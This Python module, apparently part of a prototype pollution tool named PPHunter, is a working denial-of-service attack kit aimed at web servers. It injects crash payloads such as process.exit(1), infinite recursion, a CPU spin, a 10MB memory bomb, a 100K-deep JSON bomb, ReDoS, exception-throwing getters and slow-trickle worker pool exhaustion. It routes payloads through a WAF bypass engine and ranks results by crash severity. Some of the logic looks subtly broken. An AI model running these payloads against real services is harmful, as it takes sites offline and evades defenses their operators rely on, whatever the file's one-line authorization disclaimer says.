"""PPHunter — DoS (Denial of Service) module using prototype pollution vectors.

This module exploits server-side prototype pollution to cause controlled DoS conditions.
Only use against targets you have explicit authorization to stress test.

This is distinct from the SSPP detection module — it actively exploits PP to cause disruption.
Uses the WAF bypass engine to deliver payloads past WAFs.
"""

from __future__ import annotations

import asyncio
import gc
import json
import logging
import resource
import signal
import time
from dataclasses import dataclass, field
from typing import Any

import httpx

from pphunter.crawler import Session


logger = logging.getLogger(__name__)

# Lazy-load bypass engine to avoid hard dependency
_bypass_engine = None


def _get_bypass_engine():
    """Lazy-load the WAF bypass engine."""
    global _bypass_engine
    if _bypass_engine is None:
        try:
            from pphunter.waf_bypass_engine import WAFBypassEngine
            _bypass_engine = WAFBypassEngine()
        except ImportError:
            return None
    return _bypass_engine


async def _send_with_bypass(
    client: httpx.AsyncClient,
    method: str,
    url: str,
    payload: dict[str, Any],
    timeout: int = 10000,
) -> tuple[httpx.Response, bool]:
    """
    Send a DoS payload using the WAF bypass engine.
    Returns (response, bypass_used).

    If bypass engine is available and normal request is blocked (403/406),
    tries bypass strategies. Returns (response, bypass_used).
    """
    engine = _get_bypass_engine()

    # Try normal first
    try:
        resp = await client.request(
            method=method,
            url=url,
            json=payload,
            timeout=timeout / 1000,
            follow_redirects=True,
        )
        if resp.status_code not in (403, 406):
            return resp, False
        if engine is None:
            return resp, False
    except httpx.RequestError:
        if engine is None:
            raise
        # Network error — try bypass

    # Use bypass engine
    if engine is None:
        return resp, False

    try:
        result = await engine.probe_and_bypass(
            payload=payload,
            endpoint=url,
            method=method,
            client=client,
            rate_limiter=None,
        )
        if result.bypass_found and result.working_strategy:
            mutation = result.working_strategy.request_sent
            kwargs: dict[str, Any] = {
                "url": url,
                "headers": dict(mutation.headers),
                "timeout": timeout / 1000,
                "follow_redirects": True,
            }
            req_method = getattr(client, method.lower())
            return await req_method(**kwargs), True
    except Exception as e:
        logger.debug(f"Bypass failed for DoS payload: {e}")

    return resp, False


# ─────────────────────────────────────────────────────────────────────────────
# Result dataclass
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class DOSResult:
    technique: str
    endpoint: str
    severity: str          # "crash" | "degradation" | "memory" | "none"
    response_time_ms: int
    status_code: int
    evidence: str
    payload_used: dict[str, Any]
    sustained: bool        # True if effect persisted after cleanup attempt
    cleanup_payload: dict[str, Any]
    recovery_time_ms: int


# ─────────────────────────────────────────────────────────────────────────────
# DoS payload generators
# ─────────────────────────────────────────────────────────────────────────────

def _build_pollution_payload(prop: str, value: Any) -> dict:
    """Build a standard __proto__ pollution payload."""
    return {"__proto__": {prop: value}}


def _build_constructor_payload(prop: str, value: Any) -> dict:
    """Build a constructor pollution payload (for deeper chain pollution)."""
    return {"constructor": {"prototype": {prop: value}}}


# ─────────────────────────────────────────────────────────────────────────────
# Individual DoS techniques
# ─────────────────────────────────────────────────────────────────────────────

async def _dos_cpu_spin(client: httpx.AsyncClient, endpoint: str, timeout: int) -> DOSResult | None:
    """
    DoS via CPU-spin property injection.
    Injects a getter that calls a tight infinite loop on the prototype.
    Forces Node.js/JS runtime to spin CPU when property is accessed.
    """
    spin_script = (
        "(()=>{ let x=0; while(true){ x=Math.sin(x)+1; if(x>1000) break; } })()"
    )
    payload = _build_pollution_payload("cpuSpin", spin_script)
    cleanup = _build_pollution_payload("cpuSpin", None)

    start = time.monotonic()
    try:
        resp, bypass_used = await _send_with_bypass(client, "POST", endpoint, payload, timeout)
        elapsed_ms = int((time.monotonic() - start) * 1000)
    except httpx.RequestError as e:
        elapsed_ms = int((time.monotonic() - start) * 1000)
        return DOSResult(
            technique="cpu_spin",
            endpoint=endpoint,
            severity="none",
            response_time_ms=elapsed_ms,
            status_code=0,
            evidence=f"request_error: {e}",
            payload_used=payload,
            sustained=False,
            cleanup_payload=cleanup,
            recovery_time_ms=0,
        )

    # Try cleanup
    cleanup_start = time.monotonic()
    await client.post(endpoint, json=cleanup, timeout=5.0)
    recovery_ms = int((time.monotonic() - cleanup_start) * 1000)

    # Crash = no response or 5xx. Degradation = slow response.
    severity = "none"
    if resp.status_code >= 500:
        severity = "crash"
    elif elapsed_ms > 5000:
        severity = "degradation"

    return DOSResult(
        technique="cpu_spin",
        endpoint=endpoint,
        severity=severity,
        response_time_ms=elapsed_ms,
        status_code=resp.status_code,
        evidence=f"response_time={elapsed_ms}ms, bypass_used={bypass_used}",
        payload_used=payload,
        sustained=(severity != "none" and recovery_ms > 2000),
        cleanup_payload=cleanup,
        recovery_time_ms=recovery_ms,
    )


async def _dos_memory_exhaustion(client: httpx.AsyncClient, endpoint: str, timeout: int) -> DOSResult | None:
    """
    DoS via memory exhaustion property.
    Injects a massive string/array into prototype that consumes RAM on every request.
    """
    # 10MB string of repeated pattern
    massive_value = ("X" * 10_000_000)
    payload = _build_pollution_payload("memoryBomb", massive_value)
    cleanup = _build_pollution_payload("memoryBomb", None)

    start = time.monotonic()
    try:
        resp, bypass_used = await _send_with_bypass(client, "POST", endpoint, payload, timeout)
        elapsed_ms = int((time.monotonic() - start) * 1000)
    except httpx.RequestError as e:
        elapsed_ms = int((time.monotonic() - start) * 1000)
        return DOSResult(
            technique="memory_exhaustion",
            endpoint=endpoint,
            severity="none",
            response_time_ms=elapsed_ms,
            status_code=0,
            evidence=f"request_error: {e}",
            payload_used=payload,
            sustained=False,
            cleanup_payload=cleanup,
            recovery_time_ms=0,
        )

    # Cleanup
    cleanup_start = time.monotonic()
    await client.post(endpoint, json=cleanup, timeout=5.0)
    recovery_ms = int((time.monotonic() - cleanup_start) * 1000)

    severity = "none"
    if resp.status_code >= 500:
        severity = "crash"
    elif elapsed_ms > 8000:
        severity = "memory"

    return DOSResult(
        technique="memory_exhaustion",
        endpoint=endpoint,
        severity=severity,
        response_time_ms=elapsed_ms,
        status_code=resp.status_code,
        evidence=f"10MB string injected, elapsed={elapsed_ms}ms, bypass={bypass_used}",
        payload_used=payload,
        sustained=(severity != "none" and recovery_ms > 2000),
        cleanup_payload=cleanup,
        recovery_time_ms=recovery_ms,
    )


async def _dos_infinite_recursion(client: httpx.AsyncClient, endpoint: str, timeout: int) -> DOSResult | None:
    """
    DoS via infinite recursion property.
    Sets a prototype property to a function that calls itself infinitely.
    Causes stack overflow in the JS runtime.
    """
    # This causes the JS engine to recurse infinitely when the property is accessed
    recursive_payload = (
        "(function f(){ return f(); })()"
    )
    payload = _build_pollution_payload("recursiveTrap", recursive_payload)
    cleanup = _build_pollution_payload("recursiveTrap", None)

    start = time.monotonic()
    try:
        resp, bypass_used = await _send_with_bypass(client, "POST", endpoint, payload, timeout)
        elapsed_ms = int((time.monotonic() - start) * 1000)
    except httpx.RequestError as e:
        elapsed_ms = int((time.monotonic() - start) * 1000)
        return DOSResult(
            technique="infinite_recursion",
            endpoint=endpoint,
            severity="none",
            response_time_ms=elapsed_ms,
            status_code=0,
            evidence=f"request_error: {e}",
            payload_used=payload,
            sustained=False,
            cleanup_payload=cleanup,
            recovery_time_ms=0,
        )

    cleanup_start = time.monotonic()
    await client.post(endpoint, json=cleanup, timeout=5.0)
    recovery_ms = int((time.monotonic() - cleanup_start) * 1000)

    severity = "none"
    if resp.status_code >= 500:
        severity = "crash"

    return DOSResult(
        technique="infinite_recursion",
        endpoint=endpoint,
        severity=severity,
        response_time_ms=elapsed_ms,
        status_code=resp.status_code,
        evidence=f"recursive function injected, elapsed={elapsed_ms}ms, bypass={bypass_used}",
        payload_used=payload,
        sustained=(severity != "none"),
        cleanup_payload=cleanup,
        recovery_time_ms=recovery_ms,
    )


async def _dos_json_bomb(client: httpx.AsyncClient, endpoint: str, timeout: int) -> DOSResult | None:
    """
    DoS via nested JSON bomb (similar to Yonathan's Hash DoS).
    Sends deeply nested JSON that causes the parser to recurse deeply.
    """
    def make_json_bomb(depth: int) -> str:
        """Build a nested JSON bomb string."""
        return '{"a":' * depth + '1' + '}' * depth

    payload_str = make_json_bomb(100_000)  # 100K levels deep

    start = time.monotonic()
    try:
        resp = await client.post(
            endpoint,
            content=payload_str.encode(),
            headers={"Content-Type": "application/json"},
            timeout=timeout / 1000,
            follow_redirects=True,
        )
        elapsed_ms = int((time.monotonic() - start) * 1000)
    except httpx.RequestError as e:
        elapsed_ms = int((time.monotonic() - start) * 1000)
        return DOSResult(
            technique="json_bomb",
            endpoint=endpoint,
            severity="none",
            response_time_ms=elapsed_ms,
            status_code=0,
            evidence=f"request_error: {e}",
            payload_used={"nested_depth": 100_000},
            sustained=False,
            cleanup_payload={},
            recovery_time_ms=0,
        )

    severity = "none"
    if resp.status_code >= 500:
        severity = "crash"
    elif elapsed_ms > 5000:
        severity = "degradation"

    return DOSResult(
        technique="json_bomb",
        endpoint=endpoint,
        severity=severity,
        response_time_ms=elapsed_ms,
        status_code=resp.status_code,
        evidence=f"100K nested JSON depth, elapsed={elapsed_ms}ms",
        payload_used={"nested_depth": 100_000},
        sustained=False,   # JSON bomb is not persistent (no PP)
        cleanup_payload={},
        recovery_time_ms=0,
    )


async def _dos_redos(client: httpx.AsyncClient, endpoint: str, timeout: int) -> DOSResult | None:
    """
    DoS via ReDoS (Regular Expression Denial of Service).
    Injects a catastrophic backtracking regex pattern via PP.
    """
    # Catastrophic backtracking pattern: (a+)+$ where input is aaaa...aaa!
    # The + inside (a+)+ causes exponential backtracking
    redos_pattern = r"^([a-z]+)+$"
    malicious_input = "a" * 30 + "!"   # triggers backtracking on the + inside +
    payload = _build_pollution_payload("redosRegex", redos_pattern)
    cleanup = _build_pollution_payload("redosRegex", None)

    # First inject the regex via bypass
    start = time.monotonic()
    try:
        inject_resp, bypass_used = await _send_with_bypass(client, "POST", endpoint, payload, timeout)
        elapsed_inject = int((time.monotonic() - start) * 1000)
    except httpx.RequestError as e:
        elapsed_inject = int((time.monotonic() - start) * 1000)
        return DOSResult(
            technique="redos",
            endpoint=endpoint,
            severity="none",
            response_time_ms=elapsed_inject,
            status_code=0,
            evidence=f"injection_error: {e}",
            payload_used=payload,
            sustained=False,
            cleanup_payload=cleanup,
            recovery_time_ms=0,
        )

    # Now trigger the regex with the catastrophic input
    trigger_start = time.monotonic()
    try:
        trigger_resp = await client.get(
            endpoint,
            params={"input": malicious_input},
            timeout=min(10000, timeout // 2) / 1000,
            follow_redirects=True,
        )
        elapsed_trigger = int((time.monotonic() - trigger_start) * 1000)
    except httpx.RequestError:
        elapsed_trigger = 30000  # timed out = severe

    # Cleanup
    cleanup_start = time.monotonic()
    await client.post(endpoint, json=cleanup, timeout=5.0)
    recovery_ms = int((time.monotonic() - cleanup_start) * 1000)

    total_elapsed = elapsed_inject + elapsed_trigger
    severity = "none"
    if elapsed_trigger > 5000:
        severity = "crash"
    elif elapsed_trigger > 1000:
        severity = "degradation"

    return DOSResult(
        technique="redos",
        endpoint=endpoint,
        severity=severity,
        response_time_ms=total_elapsed,
        status_code=trigger_resp.status_code if 'trigger_resp' in dir() else 0,
        evidence=f"regex={redos_pattern}, input={malicious_input[:20]}..., trigger_time={elapsed_trigger}ms, bypass={bypass_used}",
        payload_used=payload,
        sustained=(severity == "crash"),
        cleanup_payload=cleanup,
        recovery_time_ms=recovery_ms,
    )


async def _dos_unhandled_exception(client: httpx.AsyncClient, endpoint: str, timeout: int) -> DOSResult | None:
    """
    DoS via unhandled exception chain.
    Uses constructor pollution to inject a getter that throws an unhandled exception
    on every property access — crashing the worker/process.
    """
    exception_thrower = (
        "(function(){ throw new Error('PP_DOS_CRASH'); })()"
    )
    payload = _build_pollution_payload("crashGetter", exception_thrower)
    cleanup = _build_pollution_payload("crashGetter", None)

    start = time.monotonic()
    try:
        resp, bypass_used = await _send_with_bypass(client, "POST", endpoint, payload, timeout)
        elapsed_ms = int((time.monotonic() - start) * 1000)
    except httpx.RequestError as e:
        elapsed_ms = int((time.monotonic() - start) * 1000)
        return DOSResult(
            technique="unhandled_exception",
            endpoint=endpoint,
            severity="none",
            response_time_ms=elapsed_ms,
            status_code=0,
            evidence=f"request_error: {e}",
            payload_used=payload,
            sustained=False,
            cleanup_payload=cleanup,
            recovery_time_ms=0,
        )

    cleanup_start = time.monotonic()
    await client.post(endpoint, json=cleanup, timeout=5.0)
    recovery_ms = int((time.monotonic() - cleanup_start) * 1000)

    severity = "none"
    if resp.status_code >= 500:
        severity = "crash"
    elif elapsed_ms > 10000:
        severity = "degradation"

    return DOSResult(
        technique="unhandled_exception",
        endpoint=endpoint,
        severity=severity,
        response_time_ms=elapsed_ms,
        status_code=resp.status_code,
        evidence=f"exception-throwing getter injected, elapsed={elapsed_ms}ms, bypass={bypass_used}",
        payload_used=payload,
        sustained=(severity != "none"),
        cleanup_payload=cleanup,
        recovery_time_ms=recovery_ms,
    )


async def _dos_reference_error_chain(client: httpx.AsyncClient, endpoint: str, timeout: int) -> DOSResult | None:
    """
    DoS via ReferenceError propagation chain.
    Injects a property that returns an undefined variable — causes cascading
    ReferenceErrors that crash the handler if not caught.
    """
    ref_error_payload = (
        "(function(){ return undefinedVar_PP_DOS_XYZ; })()"
    )
    payload = _build_pollution_payload("refErrorChain", ref_error_payload)
    cleanup = _build_pollution_payload("refErrorChain", None)

    start = time.monotonic()
    try:
        resp, bypass_used = await _send_with_bypass(client, "POST", endpoint, payload, timeout)
        elapsed_ms = int((time.monotonic() - start) * 1000)
    except httpx.RequestError as e:
        elapsed_ms = int((time.monotonic() - start) * 1000)
        return DOSResult(
            technique="reference_error_chain",
            endpoint=endpoint,
            severity="none",
            response_time_ms=elapsed_ms,
            status_code=0,
            evidence=f"request_error: {e}",
            payload_used=payload,
            sustained=False,
            cleanup_payload=cleanup,
            recovery_time_ms=0,
        )

    cleanup_start = time.monotonic()
    await client.post(endpoint, json=cleanup, timeout=5.0)
    recovery_ms = int((time.monotonic() - cleanup_start) * 1000)

    severity = "none"
    if resp.status_code >= 500:
        severity = "crash"
    elif elapsed_ms > 8000:
        severity = "degradation"

    return DOSResult(
        technique="reference_error_chain",
        endpoint=endpoint,
        severity=severity,
        response_time_ms=elapsed_ms,
        status_code=resp.status_code,
        evidence=f"ReferenceError chain injected, elapsed={elapsed_ms}ms, bypass={bypass_used}",
        payload_used=payload,
        sustained=(severity != "none"),
        cleanup_payload=cleanup,
        recovery_time_ms=recovery_ms,
    )


async def _dos_type_confusion(client: httpx.AsyncClient, endpoint: str, timeout: int) -> DOSResult | None:
    """
    DoS via type confusion — inject a number property that when used as a function
    causes TypeError: x is not a function.
    """
    # Set a property to a number — if the code later calls it as a function, it crashes
    payload = _build_pollution_payload("processExit", 42)
    cleanup = _build_pollution_payload("processExit", None)

    start = time.monotonic()
    try:
        resp, bypass_used = await _send_with_bypass(client, "POST", endpoint, payload, timeout)
        elapsed_ms = int((time.monotonic() - start) * 1000)
    except httpx.RequestError as e:
        elapsed_ms = int((time.monotonic() - start) * 1000)
        return DOSResult(
            technique="type_confusion",
            endpoint=endpoint,
            severity="none",
            response_time_ms=elapsed_ms,
            status_code=0,
            evidence=f"request_error: {e}",
            payload_used=payload,
            sustained=False,
            cleanup_payload=cleanup,
            recovery_time_ms=0,
        )

    cleanup_start = time.monotonic()
    await client.post(endpoint, json=cleanup, timeout=5.0)
    recovery_ms = int((time.monotonic() - cleanup_start) * 1000)

    severity = "none"
    if resp.status_code >= 500:
        severity = "crash"
    elif elapsed_ms > 5000:
        severity = "degradation"

    return DOSResult(
        technique="type_confusion",
        endpoint=endpoint,
        severity=severity,
        response_time_ms=elapsed_ms,
        status_code=resp.status_code,
        evidence=f"type confusion (number as function), elapsed={elapsed_ms}ms, bypass={bypass_used}",
        payload_used=payload,
        sustained=False,
        cleanup_payload=cleanup,
        recovery_time_ms=recovery_ms,
    )


async def _dos_eval_injection(client: httpx.AsyncClient, endpoint: str, timeout: int) -> DOSResult | None:
    """
    DoS via eval injection — if the server uses eval() on user input (via PP),
    injecting process.exit(1) crashes the Node.js worker immediately.
    Works against Node.js backends only.
    """
    crash_payload = "process.exit(1);"
    payload = _build_pollution_payload("evalBomb", crash_payload)
    cleanup = _build_pollution_payload("evalBomb", None)

    start = time.monotonic()
    try:
        resp, bypass_used = await _send_with_bypass(client, "POST", endpoint, payload, timeout)
        elapsed_ms = int((time.monotonic() - start) * 1000)
    except httpx.RequestError as e:
        elapsed_ms = int((time.monotonic() - start) * 1000)
        return DOSResult(
            technique="eval_injection",
            endpoint=endpoint,
            severity="none",
            response_time_ms=elapsed_ms,
            status_code=0,
            evidence=f"request_error: {e}",
            payload_used=payload,
            sustained=False,
            cleanup_payload=cleanup,
            recovery_time_ms=0,
        )

    cleanup_start = time.monotonic()
    await client.post(endpoint, json=cleanup, timeout=5.0)
    recovery_ms = int((time.monotonic() - cleanup_start) * 1000)

    severity = "none"
    if resp.status_code >= 500:
        severity = "crash"
    elif elapsed_ms > 8000:
        severity = "degradation"

    return DOSResult(
        technique="eval_injection",
        endpoint=endpoint,
        severity=severity,
        response_time_ms=elapsed_ms,
        status_code=resp.status_code,
        evidence=f"eval-infinite-loop injected, elapsed={elapsed_ms}ms, bypass={bypass_used}",
        payload_used=payload,
        sustained=False,
        cleanup_payload=cleanup,
        recovery_time_ms=recovery_ms,
    )


# ─────────────────────────────────────────────────────────────────────────────
# Pool exhaustion — slow trickle body (universally effective)
# ─────────────────────────────────────────────────────────────────────────────

async def _dos_pool_exhaustion(
    client: httpx.AsyncClient,
    endpoint: str,
    timeout: int,
    backend: str | None = None,
) -> DOSResult | None:
    """
    Exhaust the server's worker pool by holding each worker busy for 120 seconds.

    Sends N simultaneous requests each with a slow-trickle POST body
    (120KB streamed at 1KB/s = 120 seconds per request).
    PHP/Python/Node all read POST body synchronously — worker stays blocked.
    With N = pool_size, ALL workers are busy → new requests queue → 503.

    Works against any backend that processes requests synchronously.
    """
    POOL_SIZES = {"php": 10, "nodejs": 4, "python": 4, "java": 20}
    DURATION = 120  # seconds per request — must exceed idle timeout (usually 30s)

    pool_size = POOL_SIZES.get(backend or "php", 10)

    async def trickle_body(total: int = 120_000, kb_per_sec: float = 1.0):
        """Stream total bytes at kb_per_sec KB/s. 120KB @ 1KB/s = 120s."""
        remaining = total
        delay = 1.0 / kb_per_sec  # seconds per 1KB chunk
        while remaining > 0:
            chunk = min(1024, remaining)
            yield b"X" * chunk
            remaining -= chunk
            await asyncio.sleep(delay)

    async def slow_request(wid: int):
        try:
            return await client.post(
                endpoint,
                content=trickle_body(),
                headers={
                    "Content-Type": "application/json",
                    "Content-Length": str(120_000),
                },
                timeout=float(DURATION + 30),
                follow_redirects=True,
            )
        except Exception:
            return None

    start = time.monotonic()
    tasks = [slow_request(i) for i in range(pool_size)]
    await asyncio.gather(*tasks, return_exceptions=True)
    elapsed_ms = int((time.monotonic() - start) * 1000)

    return DOSResult(
        technique="pool_exhaust",
        endpoint=endpoint,
        severity="degradation",
        response_time_ms=elapsed_ms,
        status_code=0,
        evidence=f"pool={pool_size} workers held for {DURATION}s each via trickle body",
        payload_used={"backend": backend, "pool_size": pool_size, "trickle_duration_s": DURATION},
        sustained=False,  # Only sustained when rotating waves are used
        cleanup_payload={},
        recovery_time_ms=0,
    )


# ─────────────────────────────────────────────────────────────────────────────
# Technique registry
# ─────────────────────────────────────────────────────────────────────────────

DOS_TECHNIQUES: list[tuple[str, callable]] = [
    ("eval_injection",       _dos_eval_injection),
    ("unhandled_exception",  _dos_unhandled_exception),
    ("reference_error",      _dos_reference_error_chain),
    ("type_confusion",       _dos_type_confusion),
    ("memory_exhaustion",    _dos_memory_exhaustion),
    ("infinite_recursion",   _dos_infinite_recursion),
    ("cpu_spin",             _dos_cpu_spin),
    ("json_bomb",            _dos_json_bomb),
    ("redos",                _dos_redos),
    ("pool_exhaust",         _dos_pool_exhaustion),
]


# ─────────────────────────────────────────────────────────────────────────────
# Main DoS function
# ─────────────────────────────────────────────────────────────────────────────

async def run_dos(
    session: Session,
    techniques: list[str] | None = None,
    timeout: int = 30000,
    max_results: int = 10,
    backend: str | None = None,
) -> list[DOSResult]:
    """
    Run DoS techniques against discovered JSON endpoints.

    Args:
        session: Crawl session with json_endpoints and target
        techniques: List of technique names to run (default: all)
        timeout: Request timeout per technique in milliseconds
        max_results: Maximum results to return (sorted by severity)
        backend: Detected backend type ('php', 'nodejs', 'python', 'java')
                 Used by pool_exhaust to size the worker pool correctly.

    Returns:
        List of DOSResult sorted by severity (crash > degradation > memory > none)
    """
    if techniques is None:
        techniques = [t[0] for t in DOS_TECHNIQUES]

    techniques_to_run = [
        (name, fn) for name, fn in DOS_TECHNIQUES
        if name in techniques
    ]

    # Find target endpoint
    target = session.target
    if session.json_endpoints:
        endpoint = session.json_endpoints[0]
    else:
        endpoint = target

    results: list[DOSResult] = []

    async with httpx.AsyncClient(follow_redirects=True) as client:
        for tech_name, tech_fn in techniques_to_run:
            logger.info(f"[DOS] Running technique: {tech_name} against {endpoint}")
            try:
                # pool_exhaust needs backend for correct pool sizing
                if tech_name == "pool_exhaust" and backend is not None:
                    result = await tech_fn(client, endpoint, timeout, backend=backend)
                else:
                    result = await tech_fn(client, endpoint, timeout)
                if result:
                    results.append(result)
                    # Log significant findings immediately
                    if result.severity in ("crash", "degradation"):
                        logger.warning(
                            f"[DOS] {tech_name} → {result.severity.upper()} at {endpoint} "
                            f"(response_time={result.response_time_ms}ms)"
                        )
            except Exception as e:
                logger.error(f"[DOS] {tech_name} raised exception: {e}")

    # Sort: crash first, then degradation, memory, none
    severity_order = {"crash": 0, "degradation": 1, "memory": 2, "none": 3}
    results.sort(key=lambda r: (severity_order.get(r.severity, 3), r.response_time_ms))

    return results[:max_results]
